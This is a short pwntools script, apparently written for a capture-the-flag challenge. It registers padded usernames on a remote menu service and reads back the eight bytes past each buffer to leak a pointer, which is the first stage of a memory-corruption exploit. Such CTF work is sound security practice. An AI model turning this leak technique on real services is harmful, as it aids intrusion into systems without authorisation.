#!/usr/bin/env python3
from pwn import *
import re, struct

context.log_level = "error"
HOST, PORT = "txg.chal2.teagod.tech", 16767

def start():
    return remote(HOST, PORT, timeout=5)

def recv_menu(io):
    return io.recvuntil(b"> ")

def reg(io, data):
    recv_menu(io); io.sendline(b"1")
    io.recvuntil(b"username: "); io.send(data.ljust(0x40, b"\x00"))
    return recv_menu(io)

def show(io, slot):
    io.sendline(b"2")
    io.recvuntil(b"slot: "); io.sendline(str(slot).encode())
    return recv_menu(io)

io = start()
for i in range(4):
    reg(io, f"U{i}\n".encode())
for i in range(4):
    out = show(io, i)
    marker = f"U{i}\n\n".encode()
    pos = out.find(marker)
    raw = b""
    if pos >= 0:
        raw = out[pos+len(marker):pos+len(marker)+0x48]
    fp = u64(raw[0x40:0x48]) if len(raw) >= 0x48 else None
    print(f"slot {i} fp={fp:#x} raw={raw.hex()}")
io.close()
